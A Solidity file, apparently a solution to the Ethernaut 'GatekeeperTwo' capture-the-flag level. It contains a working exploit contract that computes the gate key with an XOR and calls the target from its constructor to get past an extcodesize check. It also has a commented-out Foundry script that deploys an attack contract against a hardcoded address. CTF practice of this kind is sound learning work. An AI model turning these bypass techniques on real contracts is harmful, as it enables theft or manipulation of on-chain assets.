// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {GatekeeperTwo} from "z_levels/GatekepperTwo.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract Attack {   
    
//     constructor(address _gatekeeperTwo){
//         bytes8 gatekey =  bytes8(uint64(bytes8(keccak256(abi.encodePacked(msg.sender)))) ^ type(uint64).max);     // Reverse  XOR to get the gatekey
//         GatekeeperTwo(_gatekeeperTwo).enter(gatekey);
//     }

// }

// contract GatekeeperTwoScript is Script{

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         new Attack(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//         vm.stopBroadcast();
//     }
// }

interface IGkt {
    function enter(bytes8 _gateKey) external returns (bool);
} 

contract GatekeeperTwoHack{

    constructor(address _target){
        IGkt gktInterface = IGkt(_target);
        bytes8 gatekey =  bytes8(uint64(bytes8(keccak256(abi.encodePacked(address(this))))) ^ type(uint64).max);  
        gktInterface.enter{gas: 50000}(gatekey);

    }

}